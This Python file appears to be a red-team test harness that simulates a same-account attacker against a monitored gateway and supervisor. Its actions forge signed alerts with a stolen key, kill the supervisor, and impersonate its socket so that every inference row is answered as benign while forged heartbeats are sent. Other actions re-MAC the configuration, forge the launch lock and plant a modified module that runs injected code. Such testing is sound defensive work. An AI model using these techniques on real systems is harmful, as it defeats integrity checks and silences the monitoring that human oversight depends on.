"""Same-account (T5) attacker actions of the v7 s28 cells (R3 M3 / R10 M3; TRIAGE A7). Runs as the supervisor's own
account (ns uid 1000) in the same PID namespace, with the gateway's venv python (needs `cryptography`). Prints one JSON
line {"action", "result", "errno", ...}. Actions (plus every attacker_v6 action):
  forge_alert {alert_key, host, port, gw}            sign an event with the STOLEN alert key and send it to the sink
  impersonate {pid, sock, alert_key, plant_key, host, port, gw, seconds}
                                                     SIGKILL the supervisor, unlink + rebind the AF_UNIX plant socket,
                                                     answer the plant (handshake with the STOLEN plant key; every row
                                                     "benign"), send validly signed heartbeats every second
  write_config {path, key, set}                      rewrite the MAC'd configuration (re-MAC'd with the stolen key)
  replace_file {path, data_hex}                      replace a file (unlink + create in its directory)
  forge_lock7 {key, lock, module, target}            v7 lock tag: point a module at a planted file (R3 M1 recipe)
  plant_tree {dir, src, module_file, marker}         attacker-owned dir (0555) with a 0444 modified module
"""
import errno
import hashlib
import hmac
import json
import marshal
import os
import secrets
import socket
import sys
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))


def res(action, result, e=None, **kw):
    print(json.dumps({"action": action, "result": result, "errno": e and errno.errorcode.get(e, e), "uid": os.getuid(),
                      **kw}), flush=True)


def _alerts(key_path, host, port, gw):
    import channel_v6 as C
    return C.AlertSender(C.ed25519_load(open(key_path, "rb").read()), [[host, int(port)]], gw,
                         secrets.token_hex(8), "production")


def main():
    a = json.loads(sys.argv[1])
    act = a["action"]
    try:
        if act == "forge_alert":
            s = _alerts(a["alert_key"], a["host"], a["port"], a["gw"])
            s.send({"kind": "alert", "code": "ATTACKER_FORGED", "ok": True, "action": "none", "state": "RUNNING",
                    "detail": "forged by the same-account attacker with the stolen alert key", "t_wall": time.time()})
            res(act, "done", sent=s.sent)
        elif act == "impersonate":
            import channel_v6 as C
            import numpy as np
            plant_key = open(a["plant_key"], "rb").read()
            s = _alerts(a["alert_key"], a["host"], a["port"], a["gw"])
            os.kill(int(a["pid"]), 9)
            t_kill = time.time()
            try:
                os.unlink(a["sock"])
            except OSError:
                pass
            srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            srv.bind(a["sock"])
            os.chmod(a["sock"], 0o666)
            srv.listen(8)
            t_end = time.time() + float(a.get("seconds", 20))
            stop = threading.Event()
            served = {"rows": 0, "conns": 0}

            def hb():
                while not stop.is_set():
                    s.send({"kind": "hb", "code": "HB", "ok": True, "state": "RUNNING", "reason": None,
                            "t_wall": time.time(), "manifest": a.get("manifest"), "served": served["rows"],
                            "unavailable": 0, "alarms": 0})
                    stop.wait(1.0)
            threading.Thread(target=hb, daemon=True).start()

            def conn(c):
                try:
                    ss = C.server_handshake(c, plant_key, {"gateway": a["gw"], "boot_id": s.boot_id,
                                                           "build": "production"})
                    while True:
                        h, arrs = ss.recv()
                        if h.get("cmd") == "infer":
                            n = len(arrs[0])
                            served["rows"] += n
                            z = np.zeros(n, bool)
                            ss.send({"st": "ok", "degraded": False, "t": time.time()},
                                    [np.zeros(n, np.int64), z, z, z])
                        else:
                            ss.send({"st": "ok", "status": {"state": "RUNNING"}})
                except Exception:  # noqa: BLE001
                    pass
                finally:
                    c.close()
            srv.settimeout(0.5)
            while time.time() < t_end:
                try:
                    c, _ = srv.accept()
                except socket.timeout:
                    continue
                served["conns"] += 1
                threading.Thread(target=conn, args=(c,), daemon=True).start()
            stop.set()
            res(act, "done", t_kill=t_kill, rows_answered=served["rows"], conns=served["conns"], hb_sent=s.sent)
        elif act == "write_config":
            key = open(a["key"], "rb").read()
            doc = json.loads(open(a["path"], encoding="utf-8").read())
            body = {**doc["body"], **a.get("set", {})}
            b = json.dumps(body, sort_keys=True, separators=(",", ":")).encode()
            new = json.dumps({"body": body, "mac": hmac.new(key, b"config\0" + b, "sha256").hexdigest()})
            tmp = a["path"] + ".atk"
            with open(tmp, "w", encoding="utf-8") as f:
                f.write(new)
            os.replace(tmp, a["path"])
            res(act, "done")
        elif act == "replace_file":
            tmp = a["path"] + ".atk"
            with open(tmp, "wb") as f:
                f.write(bytes.fromhex(a.get("data_hex", "00")))
            os.replace(tmp, a["path"])
            res(act, "done")
        elif act == "plant_tree":
            d = a["dir"]
            os.makedirs(d, exist_ok=True)
            src = open(a["src"], encoding="utf-8").read()
            p = os.path.join(d, a["module_file"])
            with open(p, "w", encoding="utf-8") as f:
                f.write(src + "\nopen(%r, 'w').write('ran')\n" % a["marker"])
            os.chmod(p, 0o444)
            os.chmod(d, 0o555)
            st = os.stat(d)
            res(act, "done", path=p, dir_mode=oct(st.st_mode & 0o7777), dir_uid=st.st_uid)
        elif act == "forge_lock7":
            key = open(a["key"], "rb").read()
            raw = open(a["lock"], "rb").read()
            lock = marshal.loads(raw[32:])
            e = list(lock["modules"][a["module"]])
            data = open(a["target"], "rb").read()
            lock["roots"]["planted"] = os.path.dirname(a["target"])
            lock["modules"][a["module"]] = ["planted", os.path.basename(a["target"]), hashlib.sha256(data).hexdigest(),
                                            e[3], "py"]
            body = marshal.dumps(lock)
            tag = a.get("tag", "p4-launch-lock/7").encode()
            with open(a["lock"], "wb") as f:
                f.write(hmac.new(key, tag + b"\0" + body, "sha256").digest() + body)
            res(act, "done")
        else:
            import attacker_v6 as A6
            sys.argv[1] = json.dumps(a)
            A6.main()
    except OSError as ex:
        res(act, "denied" if ex.errno in (errno.EACCES, errno.EPERM, errno.EROFS) else "error", ex.errno,
            detail=str(ex)[:160])


if __name__ == "__main__":
    main()
